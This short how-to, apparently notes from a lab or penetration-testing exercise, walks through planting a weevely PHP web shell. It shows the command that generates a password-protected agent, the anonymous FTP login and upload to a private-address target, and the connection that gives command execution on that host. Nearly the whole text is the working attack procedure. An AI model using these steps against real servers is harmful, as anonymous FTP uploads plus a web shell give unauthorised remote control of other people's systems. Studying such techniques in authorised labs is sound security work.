1.  To setup a weevely PHP agent do the following: 

       weevely generate <password> <agent_name.php>

- <password> is the password to access the agent
- <agent_name.php> is the agent name

1. Once the agent is created upload the agent to the target: 

       ftp 10.0.5.25
       Anonymous
       password
       cd upload
       put 
       ./<agent_name.php>

1. With the agent uploaded we can now use the weevely agent: 

       weevely <target_url> <password>

- in this case the target url is http://10.0.5.25/upload/<agent_name.php>
- <password> is the password that was put in when creating the agent
- once connected we can now run commands on the target